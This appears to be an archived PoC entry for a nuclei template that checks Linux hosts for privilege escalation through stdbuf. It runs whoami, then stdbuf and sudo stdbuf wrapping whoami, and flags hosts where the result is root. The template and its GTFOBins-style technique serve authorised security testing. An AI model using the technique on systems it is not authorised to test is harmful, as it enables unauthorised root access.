---
title: 'privesc-stdbuf: stdbuf - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: stdbuf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-stdbuf.yaml
biupoc_url: https://poc.biu.life/ti/Rl_yg7XC1s5SkmLuXtqOlVzZz_GIo6xvM--cAjKaFmZSCE6k03-xk1f1zZXDf8V32k9PiML-Xt1VeZIUWF7_
references:
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/stdbuf.html
- https://gtfobins.github.io/gtfobins/stdbuf/
- https://github.com/Sp4c3Tr4v3l3r/OSCP/blob/main/Linux%20Privilege%20Escalation.md
- https://hacklido.com/blog/946-suid-exploits-uncovered-a-step-by-step-privilege-escalation-guide
- https://pwn.college/privilege-escalation~6d04fe7a/suid/
- https://www.elastic.co/guide/en/security/8.19/privilege-escalation-via-suid-sgid.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-stdbuf.yaml
---

# privesc-stdbuf: stdbuf - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Rl_yg7XC1s5SkmLuXtqOlVzZz_GIo6xvM--cAjKaFmZSCE6k03-xk1f1zZXDf8V32k9PiML-Xt1VeZIUWF7_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：stdbuf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The stdbuf command is used to modify the buffering operations of another command. It can be used to adjust the input/output buffering of a command, which can be useful for controlling the flow of data and improving the performance of certain operations.

## PoC

```yaml
id: privesc-stdbuf

info:
  name: stdbuf - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The stdbuf command is used to modify the buffering operations of another command. It can be used to adjust the input/output buffering of a command, which can be useful for controlling the flow of data and improving the performance of certain operations.
  reference:
    - https://gtfobins.github.io/gtfobins/stdbuf/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,stdbuf,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      stdbuf -i0 whoami

  - engine:
      - sh
      - bash
    source: |
      sudo stdbuf -i0 whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a0048304602210085cba2a30005f4f9c23a11929f87585140347123e6bec9a5819aa7c245f601f7022100a3b46722f3fa1c936780bd46b5b1ab2003171ee49e74bab5877174a53fad9fab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-stdbuf-stdbuf-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-stdbuf-stdbuf-privilege-escalation.yaml)


## 参考链接

- https://ihsansencan.github.io/privilege-escalation/linux/binaries/stdbuf.html
- https://gtfobins.github.io/gtfobins/stdbuf/
- https://github.com/Sp4c3Tr4v3l3r/OSCP/blob/main/Linux%20Privilege%20Escalation.md
- https://hacklido.com/blog/946-suid-exploits-uncovered-a-step-by-step-privilege-escalation-guide
- https://pwn.college/privilege-escalation~6d04fe7a/suid/
- https://www.elastic.co/guide/en/security/8.19/privilege-escalation-via-suid-sgid.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-stdbuf.yaml
